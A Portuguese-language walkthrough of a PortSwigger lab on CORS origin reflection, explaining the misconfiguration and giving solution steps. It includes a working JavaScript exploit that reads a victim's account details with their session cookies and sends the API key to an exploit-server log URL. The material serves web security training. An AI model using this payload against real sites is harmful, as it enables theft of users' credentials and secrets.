# Lab 01 — CORS Vulnerability with Basic Origin Reflection

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack
**Categoria:** CORS

## Objetivo

Explorar reflexão de origem para roubar a chave API do administrador.

## Vulnerabilidade

O endpoint `/accountDetails` retorna dados sensíveis (incluindo chave API) e reflete qualquer `Origin` no header `Access-Control-Allow-Origin` com `Access-Control-Allow-Credentials: true`. Isso significa que qualquer domínio pode fazer requisições autenticadas e ler a resposta.

**Verificação no Burp Repeater:**
```http
GET /accountDetails HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Origin: https://site-qualquer.com
Cookie: session=SEU_COOKIE

→

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://site-qualquer.com
Access-Control-Allow-Credentials: true
{"username":"wiener","email":"...","apikey":"CHAVE_SECRETA"}
```

## Passos para resolver

1. Login como `wiener:peter` → observar requisição AJAX para `/accountDetails`
2. No Burp Repeater, adicionar `Origin: https://qualquer.com` → confirmar reflexão
3. Hospedar exploit no exploit server
4. "Store" → "View exploit" (testar localmente) → "Deliver exploit to victim"
5. Acessar log do exploit server → localizar `apikey` da vítima

## Exploit / Payload

```html
<html>
  <body>
    <script>
      var req = new XMLHttpRequest();

      req.onload = function() {
        // Exfiltrar resposta completa para o log do exploit server
        location = 'https://SEU-EXPLOIT-SERVER-ID.exploit-server.net/log?data='
                   + encodeURIComponent(this.responseText);
      };

      req.open('GET', 'https://SEU-LAB-ID.web-security-academy.net/accountDetails', true);
      req.withCredentials = true;  // inclui cookies de sessão da vítima
      req.send();
    </script>
  </body>
</html>
```

## Por que funciona

A Same-Origin Policy normalmente impediria que o script lesse a resposta de uma origem diferente. Porém, quando o servidor responde com `Access-Control-Allow-Origin` contendo a origem do atacante e `Access-Control-Allow-Credentials: true`, o navegador permite que o script leia a resposta e inclua cookies de sessão. A misconfiguration de refletir qualquer `Origin` sem validação transforma o CORS em um mecanismo de permissão universal — qualquer domínio se torna confiável, incluindo o do atacante. A resposta contém a chave API da vítima, que é então exfiltrada para o log do exploit server.
